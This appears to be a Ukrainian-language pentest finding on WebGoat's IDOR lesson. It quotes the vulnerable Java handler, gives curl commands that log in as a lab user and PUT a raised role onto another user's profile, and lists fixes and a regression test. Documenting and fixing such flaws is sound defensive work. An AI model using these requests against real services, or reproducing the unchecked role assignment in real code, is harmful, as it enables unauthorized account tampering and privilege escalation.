# F2 – Редагування чужого профілю та підвищення ролі (IDOR + ескалація)

| Параметр | Значення |
|----------|----------|
| Маршрут | `PUT /WebGoat/IDOR/profile/{userId}` |
| Клас цілі | `org.owasp.webgoat.lessons.idor.IDOREditOtherProfile` |
| CWE | **CWE-639** + **CWE-269** Improper Privilege Management |
| OWASP | A01:2021 Broken Access Control |
| CVSS 3.1 | `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` = **8.1 (High)** |
| STRIDE | Tampering / Elevation of Privilege |

## Суть вразливості

Обробник приймає `userId` зі шляху **та** профіль із тіла запиту і виконує запис, не
звіряючи `userId` із принципалом. Код цілі прямо коментує проблему:

```java
// this is where it starts ... accepting the user submitted ID and assuming it will be
// the same as the logged in userId and not checking for proper authorization
UserProfile currentUserProfile = new UserProfile(userId);
...
currentUserProfile.setRole(userSubmittedProfile.getRole());  // зміна ролі без контролю
```

Зловмисник не лише редагує чужий профіль, а й **підвищує роль** (умова успіху уроку –
`role <= 1` та `color = "red"`), тобто досягає вертикальної ескалації привілеїв.

## Відтворення

```bash
curl -s -c jar.txt -d "username=tom&password=cat" \
     http://127.0.0.1:8080/WebGoat/IDOR/login

# АТАКА: PUT на чужий userId із підвищенням ролі
curl -s -b jar.txt -X PUT \
     -H "Content-Type: application/json" \
     -d '{"role":1,"color":"red","userId":"2342388"}' \
     http://127.0.0.1:8080/WebGoat/IDOR/profile/2342388
#   ← відповідь success: чужий профіль змінено, роль = 1 (адмін-рівень)
```

**Ознака успіху:** відповідь містить `lessonCompleted: true` та оновлений чужий профіль з
`role: 1`.

## Докази

> 🖼️ **Слот Д1 (знімок екрана).** curl-команда PUT + відповідь сервера з оновленим чужим
> профілем і підвищеною роллю. Файл: `evidence/F2/F2-edit-escalate.png`.

## Усунення

1. **Ігнорувати** `userId` зі шляху/тіла для операцій над «власним» ресурсом – брати з
   принципала.
2. Поле `role` **не приймати** від клієнта взагалі (mass assignment); зміна ролі – лише
   через окремий адмін-ендпоінт із `@PreAuthorize("hasRole('ADMIN')")`.
3. Для редагування чужого профілю вимагати відповідної ролі, інакше `403`.

Див. `fixes/0002-idor-edit-ac.patch`, еталон `SecureProfileController.java`.

**Регресійний тест:** `tests/java/IDOREditProfileRegressionTest.java` – PUT на чужий
`userId` → `403`; спроба передати `role` у тілі ігнорується.
